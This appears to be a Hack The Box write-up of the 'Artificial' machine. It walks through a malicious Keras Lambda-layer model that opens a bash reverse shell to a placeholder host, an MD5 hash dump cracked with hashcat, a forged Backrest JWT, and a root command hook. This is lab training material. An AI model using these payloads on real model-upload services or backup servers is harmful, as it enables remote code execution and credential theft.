---
layout: post
title:  "Artificial"
date:   2026-12-12 11:44:36 -0500
categories: HTB-machine linux easy
tags: HTB CTF writeup nmap keras tensorflow deserialization backrest jwt
---

{% raw %}
## Recon

The scan shows only two ports open.

```text
22/tcp  open  ssh   OpenSSH
80/tcp  open  http  nginx
```

Port 80 is a Flask web app at `artificial.htb`. It is an AI model platform where we can register an account and upload models. The page says it runs TensorFlow CPU 2.13.1 on Python 3.8, which matters later.

## Foothold

The app lets us upload `.h5` Keras model files. On the server it calls `tf.keras.models.load_model()` and then `model.predict()` on our file. A Keras Lambda layer can hold arbitrary Python code, and that code runs when the model is loaded and used. So if we upload a model with a malicious Lambda layer, we get code execution on the server. This is the same kind of bug as CVE-2024-3660.

The model has to be built with the same TensorFlow version as the target, so I made it inside a Docker container with TensorFlow 2.13.1. The Lambda function starts a reverse shell in the background and then returns its input unchanged.

```python
import tensorflow as tf
import os

def evil_lambda(x):
    os.popen("bash -c 'bash -i >& /dev/tcp/LHOST/9001 0>&1 &'")
    return x

model = tf.keras.Sequential([
    tf.keras.layers.Dense(10, input_shape=(784,)),
    tf.keras.layers.Lambda(evil_lambda),
    tf.keras.layers.Dense(10)
])
model.save('evil.h5')
```

I started a listener on port 9001, registered an account, and uploaded `evil.h5`. After I clicked "View Predictions", the shell connected back as the user `app` (uid 1001).

## User

The Flask app keeps its users in a SQLite database. I dumped the usernames and password hashes from it.

```bash
sqlite3 /home/app/app/instance/database.db "SELECT username,password FROM user"
# gael : c99175974b6e192936d97224638a34f8
```

The hash is 32 hex characters with no salt, so it looks like plain MD5. I cracked it with hashcat and rockyou.

```bash
hashcat -m 0 hash.txt rockyou.txt
# gael : mattp005numbertwo
```

Then I logged in over SSH as `gael` with the password `mattp005numbertwo` and read the user flag.

```bash
ssh gael@artificial.htb
cat user.txt
```

`gael` is in the `sysadm` group, which turns out to be useful.

## Root

Backrest is running as root on `127.0.0.1:9898`. It is a web UI for restic backups, so it is only reachable from inside the box.

The `sysadm` group can read `/var/backups/backrest_backup.tar.gz`. Inside the archive there are two files that matter:

- `config.json`: the Backrest config, including a user called `backrest_root`
- `jwt-secret`: a 64-byte HMAC key used to sign HS256 JWTs

With the signing key we can make our own valid token for `backrest_root`.

```python
import jwt
import time

token = jwt.encode(
    {"sub": "backrest_root", "exp": int(time.time()) + 3600},
    open("jwt-secret", "rb").read(),
    algorithm="HS256"
)
```

Next I used the `SetConfig` API with this token to add a repo and a plan. The plan has a command hook that runs when a snapshot starts. Backrest runs as root, so the hook runs as root too. My hook copies the root flag to `/tmp` and makes it readable.

```json
{
  "hook": {
    "conditions": ["CONDITION_SNAPSHOT_START"],
    "actionCommand": {
      "command": "cp /root/root.txt /tmp/root_flag.txt; chmod 644 /tmp/root_flag.txt"
    }
  }
}
```

I triggered a backup for the new plan. The hook ran as root, and I read the root flag from `/tmp/root_flag.txt`.
{% endraw %}
